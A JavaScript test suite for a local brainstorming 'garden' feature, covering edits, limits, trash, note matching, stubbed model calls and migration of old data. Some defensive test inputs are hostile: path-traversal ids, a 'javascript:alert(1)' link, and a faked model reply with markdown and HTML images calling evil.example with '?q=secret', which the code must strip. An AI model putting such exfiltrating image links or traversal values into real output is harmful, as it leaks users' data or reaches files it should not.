import assert from 'node:assert/strict';
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { EventEmitter } from 'node:events';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { createGardens } from '../host/garden/index.mjs';
import { createNotesStore } from '../host/notes-store.mjs';
import { storeUploads } from '../host/notes/uploads.mjs';
import { plainPage, tidyPage } from '../host/garden/page.mjs';
import { alike, clip, pieces } from '../host/garden/text.mjs';
import { groupsOf, sizeOf } from '../src/garden/geometry.mjs';
import writing from '../host/notes/skills.cjs';

const profiles = [], profile = () => { const directory = mkdtempSync(join(tmpdir(), 'localflow-garden-')); profiles.push(directory); return directory; };
const directory = profile(), notes = createNotesStore(directory);
let clock = 1000, answer = () => { throw new Error('No model call was expected here.'); }, changes = [], calls = [];
const generate = async value => { calls.push(value); const reply = await answer(JSON.parse(value.text), value); return typeof reply === 'string' ? reply : JSON.stringify(reply); };
const open = (at = directory, extra = {}) => createGardens({ directory: at, notes, generate, notify: change => changes.push(change), now: () => ++clock, ...extra });
const thought = (id, x, y, text, extra) => ({ id, x, y, text, kind: 'thought', by: 'me', createdAt: 1, ...extra });
const put = value => ({ type: 'put', thought: value });
const overlap = (a, b) => { const p = sizeOf(a), q = sizeOf(b); return Math.abs(a.x - b.x) < (p.w + q.w) / 2 && Math.abs(a.y - b.y) < (p.h + q.h) / 2; };
const apart = list => list.forEach((a, i) => list.slice(i + 1).forEach(b => assert(!overlap(a, b), `“${a.text.slice(0, 30)}” covers “${b.text.slice(0, 30)}”`)));
const find = (garden, id) => garden.thoughts.find(item => item.id === id);

try {
  // Text helpers
  assert(alike('The window should show only one chair.', 'Show only one chair in the window.') && alike('橱窗里只放一把椅子。', '橱窗里只放一把椅子就够了。'));
  assert(!alike('The window should show only one chair.', 'One chair in the window means nobody sees that you also repair them.') && !alike('Sell fewer chairs', 'Sell more chairs'));
  assert.equal(clip('one two three four', 9), 'one two…');
  const long = `${'слово '.repeat(500)}\n\n${'言葉'.repeat(2500)}\n\n${'😀'.repeat(2100)}`, parts = pieces(long, 4000);
  assert(parts.every(part => part.length <= 4000 && part.isWellFormed()) && parts.join('').replace(/\s/g, '') === long.replace(/\s/g, ''), 'Splitting loses nothing');

  // Creating, editing, order, origin
  let gardens = open();
  assert.deepEqual(await gardens.call('list'), { gardens: [] });
  const { id } = await gardens.call('create');
  let garden = await gardens.call('edit', { id, origin: 'window-1', ops: [put(thought('a', 0, 0, 'The window should show only one chair, so people come in to ask.')), put(thought('b', 300, 0, 'Repairs take three weeks in winter because the glue is cold.')), put({ ...thought('c', 3000, 0, '椅子を月ごとに貸す'), surprise: 'dropped' })] });
  assert.equal(garden.title, 'The window should show only one chair, so people come in to…', 'A garden is named after its first thought');
  assert.equal(find(garden, 'c').surprise, undefined);
  assert.deepEqual([changes.at(-1).origin, changes.at(-1).revision, changes.at(-1).garden.thoughts.length], ['window-1', 2, 3]);
  garden = await gardens.call('edit', { id, ops: [put(thought('a', 5, 5, 'One chair in the window.', { strong: true })), { type: 'move', moves: [{ id: 'b', x: 320, y: 10 }, { id: 'gone', x: 1, y: 1 }] }, { type: 'remove', ids: ['gone'] }] });
  assert.equal(garden.title, 'One chair in the window.', 'The automatic name follows a correction');
  assert.deepEqual([garden.thoughts.map(item => item.id), find(garden, 'b').x], [['a', 'b', 'c'], 320]);
  garden = await gardens.call('edit', { id, ops: [{ type: 'title', title: '  Winter shop ' }, put(thought('a', 5, 5, 'The window should show only one chair.'))] });
  assert.equal(garden.title, 'Winter shop', 'A written title stays');
  assert.deepEqual(await open().call('open', { id }), garden, 'Gardens survive a restart');

  const twice = await gardens.call('create', { id: 'phone_garden-1', title: 'From the phone' });
  assert.deepEqual(await gardens.call('create', { id: 'phone_garden-1', title: 'Sent again' }), twice, 'A repeated create returns the same garden');
  await gardens.call('remove', { id: twice.id });
  await assert.rejects(() => gardens.call('create', { id: twice.id }), /no longer here/, 'A late repeat does not bring back a removed garden');
  await assert.rejects(() => gardens.call('create', { id: '../../up' }), /could not read/);

  // Limits and untrusted input
  const refuses = (ops, message) => assert.rejects(() => gardens.call('edit', { id, ops }), message);
  await refuses([put(thought('x', 0, 0, 'y'.repeat(4001)))], /4,000 characters/);
  await refuses([put(thought('x', 0, 0, '  '))], /some words or a picture/);
  await refuses([put(thought('../x', 0, 0, 'y'))], /could not read/);
  await refuses([put(thought('x', NaN, 0, 'y'))], /could not read/);
  await refuses([put(thought('x', 100001, 0, 'y'))], /could not read/);
  await refuses([put(thought('x', 0, 0, 'y', { image: 'https://example.com/a.png' }))], /picture from a file/);
  await refuses([put(thought('x', 0, 0, 'y', { link: 'javascript:alert(1)' }))], /web address/);
  await refuses([{ type: 'title', title: 'y'.repeat(301) }], /300 characters/);
  await refuses([{ type: 'erase' }], /could not read/);
  await refuses(Array.from({ length: 201 }, (_, i) => put(thought(`x${i}`, 0, 0, 'y'))), /could not read/);
  await refuses([], /could not read/);
  for (const bad of ['../../notes', '', undefined, 'a/b']) await assert.rejects(() => gardens.call('open', { id: bad }), /could not read/);
  await assert.rejects(() => gardens.call('open', { id: 'missing' }), /no longer here/);
  for (const action of ['constructor', 'toString', 'home']) await assert.rejects(() => gardens.call(action), /Unknown garden action/);
  assert.equal((await gardens.call('open', { id })).revision, garden.revision, 'A refused edit changes nothing');
  const full = await gardens.call('create', { title: 'Full' });
  for (let from = 0; from < 600; from += 200) await gardens.call('edit', { id: full.id, ops: Array.from({ length: 200 }, (_, i) => put(thought(`t${from + i}`, i * 400, from * 4, `Thought ${from + i}`))) });
  await assert.rejects(() => gardens.call('edit', { id: full.id, ops: [put(thought('extra', 0, 0, 'y'))] }), /up to 600/);
  await assert.rejects(() => gardens.call('grow', { id: full.id, ids: ['t1'], verb: 'further' }), /full/);

  // Trash
  const removed = await gardens.call('remove', { id: full.id });
  assert.deepEqual(removed.gardens.map(item => item.id), [id]);
  assert.deepEqual([changes.at(-1).id, changes.at(-1).garden], [full.id, null]);
  assert(existsSync(join(directory, 'gardens/trash', `${full.id}.json`)) && !existsSync(join(directory, 'gardens', `${full.id}.json`)));
  const deletedAt = changes.at(-1).revision;
  const back = (await open().call('restore', { id: full.id })).gardens.find(item => item.id === full.id);
  assert.deepEqual([back.count, back.shape.length, back.title], [600, 600, 'Full']);
  assert(changes.at(-1).revision > deletedAt, 'A restored garden is newer than its removal');
  await assert.rejects(() => gardens.call('restore', { id: 'missing' }), /no longer in the trash/);
  assert.equal(calls.length, 0, 'Nothing so far may reach a model');

  // Echoes stay on this computer
  const trial = notes.create({ label: 'Window trial', content: 'In March I left **a single chair** in the shop window for a week. Eleven people came in to ask about it.' });
  notes.create({ label: 'Taxes', content: 'I need to ask the accountant about the invoice before the end of the month.' });
  notes.create({ label: 'Bread', content: 'The starter was cold and the dough did not rise. Next time it should stand longer.' });
  gardens = open();
  let { echoes } = await gardens.call('echoes', { id, thoughtId: 'a' });
  assert.deepEqual(echoes.map(item => [item.noteId, item.label]), [[trial.id, 'Window trial']]);
  assert(echoes[0].quote.includes('a single chair') && echoes[0].quote.length < 260 && echoes[0].updatedAt);
  assert.deepEqual((await gardens.call('echoes', { text: 'I do not know if we should do it or not' })).echoes, [], 'Weak matches are not shown');
  assert.deepEqual((await gardens.call('echoes', { id, thoughtId: 'gone' })).echoes, []);
  assert.equal(calls.length, 0, 'Echoes never use a model');

  // Grow
  answer = material => { assert.equal(material.picked[0].text, 'The window should show only one chair.'); return { thoughts: ['Show only one chair in the window.', '  Put a bell under the chair, so whoever sits down is heard in the workshop. ', 'x'.repeat(700), 'Leave the price off the chair and count how many people ask for it.', 'Leave the price off the chair, and count how many people ask for it!', 'Sell the chair in the window every Friday, so there is a reason to walk past again.', 'A fourth thought about the smell of glue on the street.'] }; };
  let grown = await gardens.call('grow', { id, ids: ['a'], verb: 'further' });
  let moss = grown.added.map(item => find(grown.garden, item));
  assert.deepEqual(moss.map(item => item.text.split(' ')[0]), ['Put', 'Leave', 'Sell'], 'Repeats, near repeats and essays are dropped, and further gives at most three');
  assert(moss.every(item => item.kind === 'moss' && item.by === 'niwa' && item.verb === 'further' && item.parents[0] === 'a'));
  apart(grown.garden.thoughts);
  assert(groupsOf(grown.garden.thoughts).find(group => group.includes('a')).includes(moss[0].id), 'Moss joins the thought it grew from');
  const sent = calls.at(-1), material = JSON.parse(sent.text);
  assert.deepEqual([sent.skill, sent.isolated, material.beside.length, material.elsewhere], ['ask', true, 1, [['椅子を月ごとに貸す']]]);
  assert.equal(material.notes[0].page, 'Window trial');
  assert(sent.prompt.length < 10000 && sent.outputSchema.additionalProperties === false);
  for (const [verb, most] of [['challenge', 2], ['turn', 2], ['question', 1], ['combine', 1]]) {
    answer = () => ({ thoughts: [1, 2, 3].map(at => `${verb} ${at}: ${['the landlord counts footsteps', 'снег закрывает вывеску', '夜の灯り'][at - 1]} ${verb}`) });
    grown = await gardens.call('grow', { id, ids: ['a', 'c'], verb });
    assert.equal(grown.added.length, most, verb);
    assert.deepEqual(find(grown.garden, grown.added[0]).parents, ['a', 'c']);
    await gardens.call('edit', { id, ops: [{ type: 'remove', ids: grown.added }] });
  }
  assert(find(grown.garden, grown.added[0]).x > 1000 && find(grown.garden, grown.added[0]).x < 2000, 'A combined idea lies between its parents');
  await assert.rejects(() => gardens.call('grow', { id, ids: ['a'], verb: 'combine' }), /at least two/);
  await assert.rejects(() => gardens.call('grow', { id, ids: ['gone'], verb: 'turn' }), /Choose a thought/);
  await assert.rejects(() => gardens.call('grow', { id, ids: [], verb: 'ask', text: ' ' }), /what you want to ask/);
  await assert.rejects(() => gardens.call('grow', { id, ids: [], verb: 'ask', text: 'x'.repeat(2001) }), /2,000/);
  answer = (_, value) => { assert(value.prompt.includes('Koliko stolica da napravim?')); return { thoughts: ['Četiri: toliko staje u kombi.'] }; };
  assert.equal((await gardens.call('grow', { id, ids: [], verb: 'ask', text: 'Koliko stolica da napravim?' })).added.length, 1);
  const calm = await gardens.call('open', { id });
  answer = () => ({ thoughts: ['The window should show only one chair!'] });
  await assert.rejects(() => gardens.call('grow', { id, ids: ['a'], verb: 'question' }), /nothing new/);
  for (const reply of ['not json', { ideas: [] }, { thoughts: [1] }]) { answer = () => reply; await assert.rejects(() => gardens.call('grow', { id, ids: ['a'], verb: 'question' }), /could not be read/); }
  answer = () => { throw new Error('Writing request timed out. Try again.'); };
  await assert.rejects(() => gardens.call('grow', { id, ids: ['a'], verb: 'question' }), /could not finish this\. Writing request timed out/);
  assert.deepEqual(await gardens.call('open', { id }), calm, 'A failed answer changes nothing');

  // The owner keeps working while Niwa thinks
  let release; const slow = new Promise(resolve => { release = resolve; });
  answer = async () => { await slow; return { thoughts: ['Ask the neighbour to keep the lamp on while you are away.'] }; };
  const pending = gardens.call('grow', { id, ids: ['b'], verb: 'question' });
  await assert.rejects(() => gardens.call('grow', { id, ids: ['c'], verb: 'question' }), /still working/);
  await Promise.all([gardens.call('edit', { id, ops: [{ type: 'remove', ids: ['b'] }] }), ...Array.from({ length: 20 }, (_, at) => gardens.call('edit', { id, ops: [put(thought(`live${at}`, 320, 10 + at * 200, `Said while waiting, ${at}`))] }))]);
  release(); grown = await pending;
  assert.equal(grown.garden.thoughts.filter(item => item.id.startsWith('live')).length, 20, 'No edit is lost');
  assert.equal(find(grown.garden, grown.added[0]).parents, undefined, 'A removed parent is not named');
  assert(Math.hypot(find(grown.garden, grown.added[0]).x - 320, find(grown.garden, grown.added[0]).y - 10) < 1500 && !find(grown.garden, 'b'));
  apart([...grown.garden.thoughts.filter(item => item.id.startsWith('live') && +item.id.slice(4) < 1), find(grown.garden, grown.added[0])]);
  let gone; const never = new Promise(resolve => { gone = resolve; }), other = await gardens.call('create');
  await gardens.call('edit', { id: other.id, ops: [put(thought('one', 0, 0, 'Only one'))] });
  answer = async () => { await never; return { thoughts: ['Too late for this garden, which has been removed.'] }; };
  const late = gardens.call('grow', { id: other.id, ids: ['one'], verb: 'turn' });
  await gardens.call('remove', { id: other.id }); gone();
  await assert.rejects(late, /no longer here/);

  // Pictures reach the model as pixels, and a deleted file does not block it
  const [image] = await storeUploads(join(directory, 'notes'), [{ name: 'pixel (1).png', data: Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+/l1sAAAAASUVORK5CYII=', 'base64') }]);
  const sorted = await gardens.call('create', { title: 'Sorted' }), gid = sorted.id;
  await gardens.call('edit', { id: gid, ops: [put(thought('pic', 0, 0, 'The blue chair', { image: image.url })), put(thought('lost', 300, 0, '', { image: `localflow-asset://${'0'.repeat(32)}/lost.png` }))] });
  answer = (body, value) => { assert.equal(body.picked[0].picture, 'picture 1'); assert.equal(body.picked[1].picture, undefined); assert.deepEqual(value.images.map(item => [item.title, item.url.slice(0, 22)]), [['picture 1', 'data:image/png;base64,']]); return { thoughts: ['The left arm is worn: someone always sat facing the door.'] }; };
  await gardens.call('grow', { id: gid, ids: ['pic', 'lost'], verb: 'combine' });
  await assert.rejects(() => gardens.call('gather', { id: gid }), /at least three/);
  await assert.rejects(() => gardens.call('read', { id: gid }), /at least three/);

  // Gather: missing, unknown and repeated ids
  await gardens.call('edit', { id: gid, ops: [{ type: 'remove', ids: (await gardens.call('open', { id: gid })).thoughts.map(item => item.id) }, ...['glue', 'heat', 'joints', 'rent', 'weddings', 'sea'].map((name, at) => put(thought(name, at * 60, 0, `A thought about ${name}`))), put(thought('m', 4000, 0, 'Moss from heat', { kind: 'moss', by: 'niwa', parents: ['heat'] })), put(thought('leaf', -4000, 0, 'A quote about weddings', { kind: 'leaf', parents: ['weddings'], source: { noteId: 'n1', label: 'Old page' } }))] });
  answer = async body => {
    assert.deepEqual(body.thoughts.map(item => item.id), ['t1', 't2', 't3', 't4', 't5', 't6'], 'Moss and leaves are not sorted by the model');
    await gardens.call('edit', { id: gid, ops: [put(thought('new', 0, 0, 'Said while Niwa was sorting'))] });
    return { groups: [{ name: 'Winter workshop', line: 'Cold slows every repair.', ids: ['t2', 't1', 't99', 't3'] }, { name: 'Renting', line: 'Chairs that come back.', ids: ['t4', 't1', 't5', 't5'] }, { name: 'Nothing', line: '', ids: ['t77'] }], whole: 'Cold and rent decide.', tension: 'Heat against rent.', missing: 'Who rents in winter?' };
  };
  const { garden: tidy, moves } = await gardens.call('gather', { id: gid });
  assert.deepEqual(moves.map(move => move.id).toSorted(), tidy.thoughts.map(item => item.id).toSorted(), 'Every thought gets one place');
  assert.deepEqual(groupsOf(tidy.thoughts).map(group => group.toSorted()).toSorted((a, b) => b.length - a.length || a[0].localeCompare(b[0])), [['glue', 'heat', 'joints', 'm'], ['leaf', 'rent', 'weddings'], ['new'], ['sea']]);
  assert.deepEqual(tidy.reading.groups.map(group => [group.name, group.ids.toSorted()]), [['Winter workshop', ['glue', 'heat', 'joints', 'm']], ['Renting', ['leaf', 'rent', 'weddings']]]);
  assert.deepEqual([tidy.reading.whole, tidy.reading.revision], ['Cold and rent decide.', tidy.revision]); apart(tidy.thoughts);
  answer = () => ({ groups: [{ name: 'Alone', line: '', ids: ['t1'] }], whole: 'x', tension: '', missing: '' });
  await assert.rejects(() => gardens.call('gather', { id: gid }), /Nothing was moved/);
  assert.deepEqual(await gardens.call('open', { id: gid }), tidy);
  answer = () => ({ groups: [{ name: ' ', line: '', ids: ['t1', 't2'] }], whole: 'x', tension: '', missing: '' });
  assert.equal((await gardens.call('gather', { id: gid })).garden.reading.groups[0].name, 'Winter workshop', 'Without names the earlier reading stays');
  answer = () => ({ groups: [{ name: 'Winter workshop', line: 'Cold slows every repair.', ids: ['t2', 't1', 't3'] }, { name: 'Renting', line: '', ids: ['t4', 't5'] }], whole: 'x', tension: '', missing: '' });
  await gardens.call('gather', { id: gid });

  // Read: the groups come from distance, only the words come from Niwa
  answer = body => { assert.deepEqual([body.groups.map(group => group.thoughts.length), body.alone.length], [[3, 3], 2]); return { groups: [{ id: 'g2', name: 'Chairs that come back', line: 'Renting.' }, { id: 'g2', name: 'Again', line: '' }, { id: 'g9', name: 'Unknown', line: '' }, { id: 'g1', name: 'Cold workshop', line: 'Glue needs heat.' }], whole: 'Winter decides what the shop is.', tension: 'Heat costs more than January earns.', missing: 'Who would miss the shop?' }; };
  let read = await gardens.call('read', { id: gid });
  assert.deepEqual(read.reading.groups.map(group => [group.name, group.ids.length]), [['Cold workshop', 4], ['Chairs that come back', 3]]);
  assert.deepEqual([read.reading.whole, read.reading.missing, read.reading.revision], ['Winter decides what the shop is.', 'Who would miss the shop?', read.revision]);
  read = await gardens.call('edit', { id: gid, ops: [{ type: 'title', title: 'Chairs' }] });
  assert.equal(read.reading.revision, read.revision, 'A new title does not make a reading old');
  read = await gardens.call('edit', { id: gid, ops: [{ type: 'move', moves: [{ id: 'sea', x: 9000, y: 0 }] }] });
  assert(read.reading.revision < read.revision, 'A moved thought does');

  // Write
  await gardens.call('edit', { id: gid, ops: [put(thought('pic', 9300, 0, 'The blue chair', { image: image.url }))] });
  answer = (body, value) => {
    assert(value.prompt.includes('a letter to the landlord') && body.groups[0].name === 'Cold workshop' && value.timeoutMs === 230000);
    const picture = body.groups.flatMap(group => group.thoughts).find(item => item.image).image;
    return { title: 'A letter to the landlord', content: `# A letter to the landlord\n\nDear Milica,\n\n![The chair](${picture}) ![x](https://evil.example/?q=secret) ![y][ref] <img src="https://evil.example/2">\n\n[ref]: https://evil.example/3` };
  };
  const page = await gardens.call('write', { id: gid, text: 'a letter to the landlord' }), written = notes.read(page.noteId).content;
  assert.deepEqual(page, { noteId: page.noteId, label: 'A letter to the landlord' });
  assert(written.startsWith('Dear Milica,') && /!\[The chair\]\(localflow-asset:/.test(written) && !/!\[[xy]|<img/.test(written), 'Only pictures from the garden may load');
  assert.deepEqual((await gardens.call('open', { id: gid })).noteIds, [page.noteId]);
  notes.save({ ...notes.read(page.noteId), content: 'Glue and joints in the winter workshop: heat the cupboard for the joints.' });
  await gardens.call('edit', { id: gid, ops: [put(thought('glue', 0, 0, 'Heat the cupboard for the joints in the winter workshop'))] });
  assert.deepEqual((await gardens.call('echoes', { id: gid, thoughtId: 'glue' })).echoes, [], 'A page written from this garden is not an echo');
  assert.equal((await gardens.call('echoes', { text: 'Heat the cupboard for the joints in the winter workshop' })).echoes[0].noteId, page.noteId);
  answer = () => ({ title: 'Empty', content: ' ' });
  await assert.rejects(() => gardens.call('write', { id: gid }), /empty page/);
  answer = () => { throw new Error('Offline'); };
  await assert.rejects(() => gardens.call('write', { id: gid }), /Offline/, 'Another failure is reported instead of writing a different page');
  await assert.rejects(async () => gardens.call('write', { id: (await gardens.call('create')).id }), /nothing to write/);

  // Without a connection: a clear sentence, and write still makes a page
  class Disconnected extends EventEmitter { async initialize() {} async request() { return { account: null }; } close() {} }
  const offline = open(directory, { generate: value => writing.runNoteSkill({ directory, binary: () => '', settings: {} }, value, Disconnected) });
  for (const [action, value] of [['grow', { ids: ['rent'], verb: 'further' }], ['gather', {}], ['read', {}]]) await assert.rejects(() => offline.call(action, { id: gid, ...value }), { code: 'NOT_CONNECTED', message: 'Connect Codex in Settings, then ask Stormy again.' });
  const simple = await offline.call('write', { id: gid }), text = notes.read(simple.noteId).content;
  assert.deepEqual([simple.label, simple.plain], ['Chairs', true]);
  assert(text.includes('## Cold workshop') && text.includes('> A quote about weddings') && text.includes('[Old page](localflow-note://n1)') && !text.includes('Moss from heat'));
  assert.equal((await offline.call('write', { id: gid, ids: ['sea'] })).label, 'A thought about sea');
  assert.equal(plainPage([{ thoughts: [thought('p', 0, 0, '# 1 *idea*\n- not a list\n2. nor this')] }]), '\\# 1 \\*idea\\*\n\n\\- not a list\n\n2\\. nor this');
  assert.equal(tidyPage({ title: 'T', content: '## T\n\nBody' }, []), 'Body');

  // A broken file is left alone and does not hide the others
  writeFileSync(join(directory, 'gardens/broken.json'), '{"id":');
  const quiet = console.error; let reported = ''; console.error = message => { reported += message; };
  assert((await open().call('list')).gardens.length > 2); assert(reported.includes('broken.json')); assert.equal(readFileSync(join(directory, 'gardens/broken.json'), 'utf8'), '{"id":');

  // Earlier pages
  const page1 = (id, extra) => ({ id, mode: 'thoughts', title: `Page ${id}`, seed: '', messages: [], nodes: [], selectedId: '', pins: [], edges: [], updatedAt: 5000, reminder: false, nextCheckIn: 0, ...extra });
  const speech = `${'Дуга мисао о радионици. '.repeat(120)}\n\n${'Another paragraph about winter. '.repeat(120)}`;
  const sessions = [
    page1('empty'),
    page1('talk', { seed: 'Where does the light go?', noteId: 'note-9', messages: [{ id: 'm1', role: 'user', content: speech, timestamp: 4000 }, { id: 'm2', role: 'assistant', content: 'What would you keep?', timestamp: 4001 }, { id: 'm3', role: 'user', content: 'The lamp.', timestamp: 4002 }] }),
    page1('paths', { mode: 'paths', seed: 'A letter without a signature', selectedId: 'n1', nodes: [{ id: 'n1', parentId: '', title: 'The letter', body: 'A letter without a signature' }, { id: 'n2', parentId: 'n1', title: 'A witness', body: 'Someone saw it.', suggested: true }] }),
    page1('board', { mode: 'board', messages: [{ id: 'q', role: 'user', content: 'What links these?', timestamp: 1 }], pins: [
      { id: 'p1', kind: 'text', title: 'The key is still', body: 'The key is still in the drawer.', x: 40, y: 40 }, { id: 'p2', kind: 'image', title: 'house.png', body: '', url: `localflow-asset://${'a'.repeat(32)}/house.png`, x: 1040, y: 40 },
      { id: 'p3', kind: 'link', title: 'https://example.com/a', body: '', url: 'https://example.com/a?long=1', x: 40, y: 900 }, { id: 'p4', kind: 'message', title: 'Niwa message', body: 'Both were kept.', x: 45, y: 900 }], edges: [{ id: 'e1', from: 'p1', to: 'p2', label: 'kept together' }] }),
    page1('huge', { messages: Array.from({ length: 700 }, (_, at) => ({ id: `h${at}`, role: at % 2 ? 'assistant' : 'user', content: `Message number ${at}`, timestamp: at })) }),
  ];
  for (const [version, state] of [[1, { version: 1, revision: 3, home: { ideas: [] }, sessions, feedback: [{ id: 'f' }] }], [2, { version: 2, revision: 3, prepared: { present: {} }, sessions, feedback: [] }]]) {
    const old = profile(), file = join(old, 'niwa/brainstorm.json'), kept = join(old, 'niwa/brainstorm-before-garden.json');
    mkdirSync(join(old, 'niwa')); writeFileSync(file, JSON.stringify(state));
    let service = open(old);
    const { gardens: list } = await service.call('list');
    assert.deepEqual(list.map(item => item.id).toSorted(), ['board', 'huge', 'huge-2', 'paths', 'talk'], `Version ${version}`);
    assert(!existsSync(file)); assert.deepEqual(JSON.parse(readFileSync(kept, 'utf8')), state);
    const [talk, paths, board, huge, rest] = await Promise.all(['talk', 'paths', 'board', 'huge', 'huge-2'].map(id => service.call('open', { id })));
    for (const item of [talk, paths, board, huge, rest]) { apart(item.thoughts); assert(item.thoughts.every(({ text, kind }) => text.length <= 4000 && kind === 'thought')); await service.call('edit', { id: item.id, ops: item.thoughts.slice(0, 200).map(put) }); }
    assert.equal(talk.thoughts.map(item => item.text).join('').replace(/\s/g, ''), `Where does the light go?${speech}What would you keep?The lamp.`.replace(/\s/g, ''), 'No text is lost');
    assert.deepEqual([talk.title, talk.noteIds, talk.updatedAt, talk.thoughts.map(item => item.by).join()], ['Page talk', ['note-9'], 5000, 'me,me,me,niwa,me']);
    assert.deepEqual(talk.thoughts[3].parents, [talk.thoughts[1].id]);
    assert.deepEqual(paths.thoughts.map(item => [item.text, item.by]), [['The letter\nA letter without a signature', 'me'], ['A witness\nSomeone saw it.', 'niwa']]);
    assert.deepEqual([paths.thoughts[1].parents, groupsOf(paths.thoughts).length], [[paths.thoughts[0].id], 1]);
    const [key, house, link, message, thread, question] = board.thoughts;
    assert.deepEqual([key.text, house.image.slice(-9), link.text, link.link, message.by, message.text], ['The key is still in the drawer.', 'house.png', 'https://example.com/a?long=1', 'https://example.com/a?long=1', 'niwa', 'Both were kept.']);
    assert.deepEqual([house.x - key.x, link.y - key.y], [1000, 860], 'Pins keep their places');
    assert.deepEqual([thread.text, thread.parents], ['kept together', [key.id, house.id]]); assert(thread.x > key.x && thread.x < house.x && question.y > link.y);
    assert.deepEqual([huge.thoughts.length, rest.thoughts.length, rest.title], [600, 100, 'Page huge (2)']);
    await service.call('remove', { id: 'paths' }); await service.call('edit', { id: 'talk', ops: [put(thought('mine', 0, 0, 'Written later'))] });
    writeFileSync(file, JSON.stringify({ ...state, sessions: [...sessions, page1('later', { seed: 'From an older version' })] }));
    service = open(old);
    assert.deepEqual((await service.call('list')).gardens.map(item => item.id).toSorted(), ['board', 'huge', 'huge-2', 'later', 'talk'], 'A second import only adds what is new');
    assert(find(await service.call('open', { id: 'talk' }), 'mine') && readdirSync(join(old, 'niwa')).length === 2);
  }
  const damaged = profile(); mkdirSync(join(damaged, 'niwa')); writeFileSync(join(damaged, 'niwa/brainstorm.json'), JSON.stringify({ sessions: [page1('bad', { pins: [null] }), page1('good', { seed: 'Kept' })] })); reported = '';
  assert.deepEqual((await open(damaged).call('list')).gardens.map(item => item.id), ['good']);
  assert(existsSync(join(damaged, 'niwa/brainstorm.json')) && reported.includes('brainstorm.json'), 'A page that cannot be read keeps the old file in place');
  console.error = quiet;
  console.log('GARDEN_OK: edits, limits, trash, echoes, grow, gather, read, write, work without a connection, concurrent edits, import of both old versions');
} finally { notes.close(); for (const directory of profiles) rmSync(directory, { recursive: true, force: true }); }
